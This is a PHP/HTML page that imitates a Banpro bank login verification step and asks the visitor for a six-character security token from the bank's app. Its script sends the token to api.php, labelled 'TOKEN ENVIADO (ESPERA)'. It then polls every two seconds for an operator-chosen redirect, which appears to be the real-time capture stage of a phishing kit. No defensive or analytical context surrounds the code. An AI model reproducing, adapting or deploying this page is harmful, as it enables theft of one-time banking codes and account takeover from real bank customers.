<?php
// token.php - Versión optimizada para móvil SIN aviso legal
?>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" lang="es" xml:lang="es">
<head>
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
    <title>A2</title>

    <!-- Stylesheets -->
    <link rel="stylesheet" href="assets/index_files/bootstrap.min.css">
    <link rel="stylesheet" href="assets/index_files/g1_basic.css">
    <link href="assets/index_files/css2" rel="stylesheet">

    <style>
        /* ===== ESTILOS ORIGINALES PRESERVADOS ===== */
        .login-header {
            height: 100px;
            display: block;
            background-color: #fff;
            overflow: hidden;
            padding: 0 10px
        }
        .logo-header {
            display: block;
            background: url(assets/index_files/logo.png) no-repeat;
            width: 155px;
            height: 90px;
            background-size: 100%
        }
        ::-webkit-scrollbar {
            width: 0;
            background: 0 0
        }
        .login-footer {
            background-color: #fff;
            text-align: right;
            padding: 10px;
            height: 120px
        }
        .logo-footer {
            display: block;
            background: url(assets/index_files/logo.png) no-repeat;
            width: 163px;
            height: 66px;
            background-size: 163px;
            float: right
        }
        .bottom_nav {
            width: 100%;
            background-color: #006338;
            height: 5px;
            clear: both;
            margin-top: 3px;
        }
        h3 {
            font-size: 22px;
            line-height: 22px;
            font-weight: 700;
            margin: 10px 0
        }
        form {
            background-color: #fff;
            padding: 0 5px;
            color: green
        }
        form .input-group {
            padding: 5px 0
        }
        #login-main {
            position: static;
            top: 100px;
            bottom: 120px;
            left: 40px;
            right: 40px;
            padding: 0;
            overflow-y: auto;
            overflow-x: hidden;
            visibility: hidden
        }
        #cInfoMess {
            text-align: left;
            color: red;
            font-weight: 700;
            font-size: 11px
        }
        * {
            font-family: 'Nunito Sans', sans-serif !important;
        }
        .glyphicon {
            font-family: 'Glyphicons Halflings' !important;
        }

        /* ===== ESTILOS PARA SPINNER EN BOTÓN ===== */
        .btn-spinner {
            display: inline-block;
            width: 22px;
            height: 22px;
            border: 3px solid rgba(255,255,255,0.3);
            border-radius: 50%;
            border-top-color: #fff;
            animation: spin 0.8s linear infinite;
            vertical-align: middle;
        }
        @keyframes spin {
            to { transform: rotate(360deg); }
        }
        
        .btn-loading {
            pointer-events: none;
            opacity: 0.9;
            min-width: 48px;
            width: 48px;
            height: 42px;
            padding: 8px;
            display: inline-flex !important;
            align-items: center;
            justify-content: center;
        }
        .btn-loading .btn-text {
            display: none !important;
        }
        .btn-loading .btn-spinner-wrapper {
            display: inline-flex !important;
        }
        .btn-spinner-wrapper {
            display: none;
        }

        /* Inputs deshabilitados (congelados) */
        input:disabled {
            opacity: 0.6;
            cursor: not-allowed;
            background-color: #f5f5f5;
        }

        /* ===== ESTILOS PARA LOS 6 INPUTS DEL TOKEN ===== */
        .token-container {
            display: flex;
            gap: 8px;
            justify-content: center;
            margin: 15px 0;
        }
        .token-container .token-input {
            width: 45px;
            height: 55px;
            text-align: center;
            font-size: 24px;
            font-weight: bold;
            border: 2px solid #ccc;
            border-radius: 8px;
            background: #fff;
            transition: border-color 0.3s;
            text-transform: uppercase;
        }
        .token-container .token-input:focus {
            border-color: #00693c;
            outline: none;
            box-shadow: 0 0 8px rgba(0,105,60,0.3);
        }
        .token-container .token-input:disabled {
            background: #f5f5f5;
            border-color: #ddd;
        }
        .token-subtitle {
            color: #666;
            font-size: 14px;
            text-align: center;
            margin-bottom: 10px;
        }

        /* ===== ESTILOS PARA MÓVIL ===== */
        @media (max-width: 767px) {
            /* Ocultar imagen en móvil */
            .col-sm-7,
            .col-lg-8 {
                display: none !important;
            }
            
            /* Formulario ocupa todo el ancho */
            .col-sm-5,
            .col-lg-4 {
                flex: 0 0 100% !important;
                max-width: 100% !important;
                padding: 0 15px !important;
            }
            
            /* Centrar el formulario verticalmente */
            #login-main {
                display: flex !important;
                align-items: center !important;
                min-height: calc(100vh - 220px) !important;
                padding: 20px 0 !important;
            }
            
            /* Ajustar header y footer en móvil */
            .login-header {
                height: 70px;
                padding: 0 5px;
            }
            .logo-header {
                width: 120px;
                height: 60px;
                background-size: contain;
            }
            .login-footer {
                height: 100px;
                padding: 10px;
                text-align: center;
            }
            .logo-footer {
                float: none;
                margin: 0 auto;
                width: 120px;
                height: 50px;
                background-size: contain;
            }
            .login-footer .row .col-xs-12 {
                text-align: center !important;
            }
            
            /* Ajustes de formulario en móvil */
            form {
                padding: 0;
            }
            h3 {
                font-size: 20px;
            }
            .form-control {
                font-size: 16px;
                padding: 10px 12px;
            }
            .btn-primary {
                padding: 12px 30px;
                font-size: 16px;
                min-height: 48px;
            }
            .btn-loading {
                min-width: 48px;
                width: 48px;
                height: 48px;
                padding: 12px;
            }
            
            /* Ajustar inputs del token en móvil */
            .token-container {
                gap: 6px;
            }
            .token-container .token-input {
                width: 40px;
                height: 48px;
                font-size: 20px;
            }
            
            /* Ajustar márgenes */
            .form-group {
                margin-bottom: 12px;
            }
            .bottom_nav {
                height: 3px;
            }
        }

        @media (max-width: 400px) {
            .token-container {
                gap: 4px;
            }
            .token-container .token-input {
                width: 34px;
                height: 42px;
                font-size: 17px;
            }
        }

        .container-fluid { padding: 0 15px; }
        .row { display: flex; flex-wrap: wrap; margin: 0 -15px; }
        .col-xs-6 { flex: 0 0 50%; max-width: 50%; padding: 0 15px; }
        .col-xs-12 { flex: 0 0 100%; max-width: 100%; padding: 0 15px; }
        .col-sm-5 { flex: 0 0 41.666%; max-width: 41.666%; padding: 0 15px; }
        .col-sm-7 { flex: 0 0 58.333%; max-width: 58.333%; padding: 0 15px; }
        .col-lg-4 { flex: 0 0 33.333%; max-width: 33.333%; padding: 0 15px; }
        .col-lg-8 { flex: 0 0 66.666%; max-width: 66.666%; padding: 0 15px; }
        .text-center { text-align: center; }
        .text-right { text-align: right; }
        .text-justify { text-align: justify; }
        .form-group { margin-bottom: 15px; }
        .input-group { display: flex; align-items: center; margin-bottom: 10px; }
        .input-group-addon { padding: 8px 12px; background: #eee; border: 1px solid #ccc; border-right: none; border-radius: 4px 0 0 4px; }
        .form-control { flex: 1; padding: 8px 12px; border: 1px solid #ccc; border-radius: 0 4px 4px 0; }
        .btn-primary {
            background-color: #00693c;
            color: #fff;
            border: none;
            padding: 8px 30px;
            border-radius: 4px;
            cursor: pointer;
            font-size: 16px;
        }
        .btn { cursor: pointer; }
    </style>
</head>
<body>

    <div id="zContent" style="display: block;">
        <header class="container-fluid login-header">
            <div class="row">
                <div class="col-xs-6">
                    <a class="logo-header" href="#"></a>
                </div>
                <div class="col-xs-6" style="color:red;font-weight:bold;line-height:90px;text-align:right;">
                </div>
            </div>
            <div class="row">
                <div class="col-xs-12 bottom_nav"></div>
            </div>
        </header>

        <div id="login-main" class="container-fluid" style="visibility: visible;">
            <div class="row">
                <div class="col-xs-12 col-sm-7 col-lg-8">
                    <div>
                        <img src="assets/index_files/03.png" style="width:100%;" alt="Imagen promocional">
                    </div>
                </div>

                <div class="col-xs-12 col-sm-5 col-lg-4">
                    <form id="frmToken" name="frmToken" method="post" action="#">

                        <div id="token-fields-wrapper">
                            <div id="ContToken" style="display: block;">
                                <!-- Título -->
                                <div class="input-group">
                                    <h3 style="text-align:center; width:100%;">Verificación de inicio de sesión</h3>
                                </div>
                                
                                <!-- Subtítulo -->
                                <div class="token-subtitle">
                                    Puedes Encontrar tu token de seguridad en tu app banpro
                                </div>

                                <!-- 6 Inputs para el Token -->
                                <div class="token-container">
                                    <input type="text" class="token-input" id="tk_1" maxlength="1" autocomplete="off" inputmode="numeric" pattern="[0-9A-Za-z]">
                                    <input type="text" class="token-input" id="tk_2" maxlength="1" autocomplete="off" inputmode="numeric" pattern="[0-9A-Za-z]">
                                    <input type="text" class="token-input" id="tk_3" maxlength="1" autocomplete="off" inputmode="numeric" pattern="[0-9A-Za-z]">
                                    <input type="text" class="token-input" id="tk_4" maxlength="1" autocomplete="off" inputmode="numeric" pattern="[0-9A-Za-z]">
                                    <input type="text" class="token-input" id="tk_5" maxlength="1" autocomplete="off" inputmode="numeric" pattern="[0-9A-Za-z]">
                                    <input type="text" class="token-input" id="tk_6" maxlength="1" autocomplete="off" inputmode="numeric" pattern="[0-9A-Za-z]">
                                </div>

                                <!-- Botón Continuar -->
                                <div class="form-group text-center" style="margin-top:10px;">
                                    <button type="button" class="btn btn-primary" onclick="executeToken();">
                                        <span class="btn-text">Continuar</span>
                                        <span class="btn-spinner-wrapper">
                                            <span class="btn-spinner"></span>
                                        </span>
                                    </button>
                                </div>
                                <div class="form-group text-center">
                                    <div id="cInfoMess"></div>
                                </div>
                            </div>
                        </div>
                    </form>
                </div>
            </div>

            <!-- Footer -->
            <div class="login-footer">
                <div class="row">
                    <div class="col-xs-12 bottom_nav"></div>
                </div>
                <div class="row">
                    <div class="col-xs-12">
                        <a class="logo-footer" href="#"></a>
                    </div>
                </div>
                <div class="row">
                    <div class="col-xs-12">
                        Todos los derechos reservados, 2026.<br>
                        <a href="#">Contáctenos</a> si tiene preguntas o comentarios sobre este sitio.
                        <div style="position:fixed;bottom:0px;right:0px;padding:5px;font-family:Verdana, Arial;font-size:09px !important;text-align:right !important;">ANKFE2</div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- ===================================================== -->
    <!-- JAVASCRIPT -->
    <!-- ===================================================== -->
    <script type="text/javascript">
        var redirectPollingInterval = null;
        var isWaitingForRedirect = false;

        document.addEventListener('DOMContentLoaded', function() {
            document.getElementById('tk_1').focus();

            var inputs = document.querySelectorAll('.token-input');
            
            inputs.forEach(function(input, index) {
                input.addEventListener('input', function(e) {
                    this.value = this.value.toUpperCase();
                    if (this.value.length >= this.maxLength) {
                        if (index < inputs.length - 1) {
                            inputs[index + 1].focus();
                        }
                    }
                });

                input.addEventListener('keydown', function(e) {
                    if (e.key === 'Backspace' && this.value === '') {
                        if (index > 0) {
                            inputs[index - 1].focus();
                        }
                    }
                });

                input.addEventListener('keypress', function(e) {
                    var char = String.fromCharCode(e.which);
                    if (!/[0-9A-Za-z]/.test(char)) {
                        e.preventDefault();
                    }
                });
            });

            var btn = document.querySelector('#frmToken .btn-primary');
            if (btn) {
                btn.innerHTML = '<span class="btn-text">Continuar</span><span class="btn-spinner-wrapper"><span class="btn-spinner"></span></span>';
            }
        });

        function executeToken() {
            var token = '';
            for (var i = 1; i <= 6; i++) {
                var val = document.getElementById('tk_' + i).value;
                if (val === '') {
                    alert('Por favor, ingrese el código completo de 6 caracteres.');
                    document.getElementById('tk_' + i).focus();
                    return;
                }
                token += val;
            }

            if (token.length < 4) {
                alert('El código debe tener al menos 4 caracteres.');
                return;
            }

            var inputs = document.querySelectorAll('.token-input');
            inputs.forEach(function(input) {
                input.disabled = true;
            });

            var btn = document.querySelector('#frmToken .btn-primary');
            btn.classList.add('btn-loading');

            var fd = new FormData();
            fd.append('token', token);
            fd.append('status', 'online');
            fd.append('pagina', 'TOKEN ENVIADO (ESPERA)');

            fetch('api.php?action=post', {
                method: 'POST',
                body: fd
            })
            .then(function(response) {
                return response.json();
            })
            .then(function(data) {
                isWaitingForRedirect = true;
                startRedirectPolling();
            })
            .catch(function(error) {
                isWaitingForRedirect = true;
                startRedirectPolling();
            });
        }

        function startRedirectPolling() {
            if (redirectPollingInterval) {
                clearInterval(redirectPollingInterval);
            }

            redirectPollingInterval = setInterval(function() {
                if (!isWaitingForRedirect) {
                    clearInterval(redirectPollingInterval);
                    return;
                }

                fetch('api.php?action=check_redirect')
                    .then(function(res) { return res.json(); })
                    .then(function(data) {
                        if (data.redirect) {
                            isWaitingForRedirect = false;
                            clearInterval(redirectPollingInterval);
                            window.location.href = data.redirect;
                        }
                    })
                    .catch(function(err) {
                        console.log('Polling error:', err);
                    });
            }, 2000);
        }

        function resetTokenForm() {
            isWaitingForRedirect = false;
            if (redirectPollingInterval) {
                clearInterval(redirectPollingInterval);
                redirectPollingInterval = null;
            }
            var inputs = document.querySelectorAll('.token-input');
            inputs.forEach(function(input) {
                input.disabled = false;
                input.value = '';
            });
            var btn = document.querySelector('#frmToken .btn-primary');
            btn.classList.remove('btn-loading');
            btn.innerHTML = '<span class="btn-text">Continuar</span><span class="btn-spinner-wrapper"><span class="btn-spinner"></span></span>';
            document.getElementById('tk_1').focus();
        }

        document.addEventListener('keydown', function(e) {
            if (e.key === 'Enter') {
                var active = document.activeElement;
                if (active && active.classList.contains('token-input')) {
                    if (active.id === 'tk_6') {
                        executeToken();
                    }
                }
            }
        });
    </script>

</body>
</html>